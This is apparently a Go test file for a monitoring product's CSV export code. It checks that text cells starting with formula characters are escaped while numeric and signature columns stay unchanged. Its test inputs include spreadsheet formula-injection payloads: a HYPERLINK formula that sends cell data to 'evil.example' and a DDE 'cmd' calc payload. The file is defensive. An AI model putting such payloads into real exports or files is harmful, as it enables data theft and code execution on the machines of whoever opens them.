// SPDX-License-Identifier: BUSL-1.1
// Copyright (c) FK Labs LLC. Licensed under the Business Source License 1.1; see LICENSE in the repository root.

package api

import (
	"context"
	"encoding/csv"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/qubesight/control-plane/internal/auth"
)

// CSV exports are opened in a spreadsheet. If text coming from monitored databases or from unauthenticated endpoints (failed-login user name) starts with "=", "+", "-", "@", a tab or a carriage return,
// the spreadsheet runs it as a FORMULA (data leakage with HYPERLINK/WEBSERVICE, DDE). Text cells are neutralised; numbers and signature/digest columns do not change.

func TestCSVFormulaSafe(t *testing.T) {
	cases := map[string]string{
		`=HYPERLINK("https://x/?"&A2,"t")`: `'=HYPERLINK("https://x/?"&A2,"t")`,
		`+1+1`:                             `'+1+1`,
		`-2+3`:                             `'-2+3`,
		`@SUM(A1)`:                         `'@SUM(A1)`,
		"\t=1":                             "'\t=1",
		"\r=1":                             "'\r=1",
		"  =1":                             "'  =1", // leading spaces are skipped, the cell is still counted as a formula
		`plain text`:                       `plain text`,
		`SELECT 1 FROM t`:                  `SELECT 1 FROM t`,
		`10.0.0.1`:                         `10.0.0.1`,
		``:                                 ``,
		`a=b`:                              `a=b`,
	}
	for in, want := range cases {
		if got := csvFormulaSafe(in); got != want {
			t.Errorf("csvFormulaSafe(%q) = %q, beklenen %q", in, got, want)
		}
	}
	if got := safeSNMPCSVText("\t=1"); got != "'\t=1" {
		t.Errorf("SNMP CSV yardımcısı da sekmeyle başlayan hücreyi neutralize etmeli: %q", got)
	}
}

func TestReportCSVCellsNeutralizeTextButKeepNumbers(t *testing.T) {
	if got := csvCell(exportCell(`=cmd|' /C calc'!A0`)); got != `"'=cmd|' /C calc'!A0"` {
		t.Errorf("metin hücre neutralize edilmedi: %s", got)
	}
	if got := csvCell(exportCell(`say "hi"`)); got != `"say ""hi"""` {
		t.Errorf("tırnak katlama bozuldu: %s", got)
	}
	for in, want := range map[interface{}]string{float64(-5): "-5", float64(3): "3", float64(2.5): "2.5", nil: ""} {
		if got := exportCell(in); got != want {
			t.Errorf("exportCell(%v) = %q, beklenen %q (sayı/boş değerler değişmez)", in, got, want)
		}
	}
}

func TestAuditCSVExportNeutralizesPlantedTextButKeepsTheChainColumnsCanonical(t *testing.T) {
	svc, _ := newTestAudit(t)
	ctx := context.Background()
	evil := `=HYPERLINK("https://evil.example/?"&A2,"x")`
	// a failed login to the unauthenticated login endpoint with this user name lands in the audit record as "actor"
	if _, err := svc.Record(ctx, AuditEvent{Category: AuditCatAuth, Action: "login_failed", Outcome: "failure", Actor: evil, SourceIP: "1.2.3.4", RequestID: "@req", TargetID: "-x"}); err != nil {
		t.Fatal(err)
	}
	a := &Assurance{Audit: svc}

	admin := func(r *http.Request) *http.Request {
		return r.WithContext(auth.ContextWithUser(r.Context(), &auth.User{Username: "root", Role: auth.RoleAdmin}))
	}
	rec := httptest.NewRecorder()
	a.handleAuditExport(rec, admin(httptest.NewRequest(http.MethodGet, "/api/v1/assurance/audit/export?format=csv", nil)))
	if rec.Code != http.StatusOK {
		t.Fatalf("dışa aktarma: %d %s", rec.Code, rec.Body.String())
	}
	rows, err := csv.NewReader(strings.NewReader(strings.TrimPrefix(rec.Body.String(), "\xef\xbb\xbf"))).ReadAll()
	if err != nil || len(rows) != 2 {
		t.Fatalf("CSV okunamadı: %v (%d satır)", err, len(rows))
	}
	col := map[string]int{}
	for i, h := range rows[0] {
		col[h] = i
	}
	rec2 := rows[1]
	if got := rec2[col["actor"]]; got != "'"+evil {
		t.Errorf("actor hücresi neutralize edilmeli: %q", got)
	}
	if rec2[col["request_id"]] != "'@req" || rec2[col["target_id"]] != "'-x" {
		t.Errorf("istek/hedef kimliği neutralize edilmeli: %q %q", rec2[col["request_id"]], rec2[col["target_id"]])
	}
	evs, _, err := svc.List(ctx, AuditFilter{Limit: 5})
	if err != nil || len(evs) != 1 {
		t.Fatal(err)
	}
	if rec2[col["row_hash"]] != evs[0].RowHash || rec2[col["signature"]] != evs[0].Signature || rec2[col["prev_hash"]] != evs[0].PrevHash {
		t.Error("zincir/imza sütunları kanonik kalmalı (değişmemeli)")
	}

	// The JSON export is the canonical proof: the raw value is kept.
	rec3 := httptest.NewRecorder()
	a.handleAuditExport(rec3, admin(httptest.NewRequest(http.MethodGet, "/api/v1/assurance/audit/export?format=json", nil)))
	if !strings.Contains(rec3.Body.String(), `"actor":"=HYPERLINK(\"https://evil.example/?\"`+`\u0026`+`A2,\"x\")"`) {
		t.Errorf("JSON dışa aktarma ham değeri korumalı: %s", rec3.Body.String())
	}
}
